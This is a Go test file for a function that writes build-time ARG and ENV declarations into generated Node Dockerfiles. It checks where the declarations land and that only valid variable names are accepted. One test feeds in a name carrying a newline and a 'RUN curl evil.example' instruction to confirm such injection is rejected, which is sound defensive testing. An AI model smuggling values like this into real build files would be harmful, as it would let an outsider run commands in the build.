package build

import (
	"strings"
	"testing"

	"github.com/stretchr/testify/require"
)

const pkgWithBuild = `{"name":"web","scripts":{"build":"next build","start":"next start"}}`

// Every shape of Node build this package generates, because the declaration
// has to land in the stage that runs the build script in each of them and
// before the script in each of them. A variable declared in the wrong stage,
// or after the RUN that needs it, is a variable the framework never sees: the
// bundle is built with whatever a dotenv file said and ships that address.
func TestDeclareBuildEnv_ReachesTheBuildScriptInEveryNodeShape(t *testing.T) {
	t.Parallel()
	shapes := map[string]struct {
		fs    mapFS
		dir   string
		build string
	}{
		"a package at the root": {
			fs:    mapFS{"package.json": pkgWithBuild, "package-lock.json": "{}"},
			build: "RUN npm run build",
		},
		"a package with its own lockfile in a directory": {
			fs:    mapFS{"apps/web/package.json": pkgWithBuild, "apps/web/package-lock.json": "{}"},
			dir:   "apps/web",
			build: "RUN npm run build",
		},
		"a workspace member": {
			fs: mapFS{
				"package.json": `{"name":"root","workspaces":["apps/*"]}`, "pnpm-lock.yaml": "",
				"pnpm-workspace.yaml": "packages:\n  - apps/*\n", "apps/web/package.json": pkgWithBuild,
			},
			dir:   "apps/web",
			build: "RUN pnpm",
		},
	}
	names := []string{"VITE_SUPABASE_URL", "NEXT_PUBLIC_SUPABASE_URL"}
	for name, shape := range shapes {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			bp := detect(t, shape.fs, shape.dir, "", 3000)
			require.Equal(t, "node", bp.Name)
			require.NotContains(t, bp.Dockerfile, "ARG ", "a generated build declares no argument of its own")

			out, ok := DeclareBuildEnv(bp, names)
			require.True(t, ok)
			// Sorted, whatever order they were asked for in, so the same
			// names always produce the same file and the same image name.
			declared := "ARG NEXT_PUBLIC_SUPABASE_URL\nENV NEXT_PUBLIC_SUPABASE_URL=$NEXT_PUBLIC_SUPABASE_URL\n" +
				"ARG VITE_SUPABASE_URL\nENV VITE_SUPABASE_URL=$VITE_SUPABASE_URL\n"
			require.Equal(t, 1, strings.Count(out, declared), out)

			// In the stage that runs the build, after its FROM and before the
			// build script. The last FROM is that stage in every shape.
			at := strings.Index(out, declared)
			stage := strings.LastIndex(out, "\nFROM ")
			if stage < 0 {
				stage = strings.Index(out, "FROM ")
			}
			script := strings.LastIndex(out, shape.build)
			require.Positive(t, script, "the fixture has no build step, so this checks nothing:\n%s", out)
			require.Less(t, stage, at, out)
			require.Less(t, at, script, "the variable is declared after the build script that reads it:\n%s", out)

			// Nothing else about the file moved.
			require.Equal(t, bp.Dockerfile, strings.Replace(out, declared, "", 1))
			// And the buildpack it was given is not written to.
			require.NotContains(t, bp.Dockerfile, "ARG ")
		})
	}
}

func TestDeclareBuildEnv_WritesOnlyVariableNamesIntoTheDockerfile(t *testing.T) {
	t.Parallel()
	bp := detect(t, mapFS{"package.json": pkgWithBuild, "package-lock.json": "{}"}, "", "", 3000)

	// A name is written into a Dockerfile. Anything that is not a variable
	// name would be an instruction of somebody else's choosing.
	out, ok := DeclareBuildEnv(bp, []string{"GOOD_ONE", "BAD\nRUN curl evil.example", "ALSO BAD", "", "9LIVES", "A=B"})
	require.True(t, ok)
	require.Contains(t, out, "ARG GOOD_ONE\nENV GOOD_ONE=$GOOD_ONE\n")
	require.NotContains(t, out, "evil.example")
	require.Equal(t, 1, strings.Count(out, "ARG "))

	// No names, no change, and still a build that could have taken them.
	out, ok = DeclareBuildEnv(bp, nil)
	require.True(t, ok)
	require.Equal(t, bp.Dockerfile, out)
}

// An image with no browser bundle in it. The process reads the variable when
// it starts, from the container, so there is nothing to compile in and the
// image stays the one every environment shares.
func TestDeclareBuildEnv_IsOnlyForABuildWithABundle(t *testing.T) {
	t.Parallel()
	for name, fs := range map[string]mapFS{
		"python": {"requirements.txt": "flask\n", "app.py": ""},
		"go":     {"go.mod": "module example.com/x\n\ngo 1.25\n", "main.go": "package main\nfunc main(){}\n"},
	} {
		bp, found := DetectBuildpack(fs, "", "python app.py", 8000)
		require.True(t, found, name)
		require.NotEqual(t, "node", bp.Name, name)
		_, ok := DeclareBuildEnv(bp, []string{"NEXT_PUBLIC_SUPABASE_URL"})
		require.False(t, ok, name)
	}
	_, ok := DeclareBuildEnv(nil, []string{"X"})
	require.False(t, ok)

	// A Node build with no runtime stage is one this function does not know
	// how to reach, and it says so instead of returning the file untouched.
	_, ok = DeclareBuildEnv(&Buildpack{Name: "node", Dockerfile: "FROM node:22\nRUN npm run build\n"}, []string{"X"})
	require.False(t, ok)
}
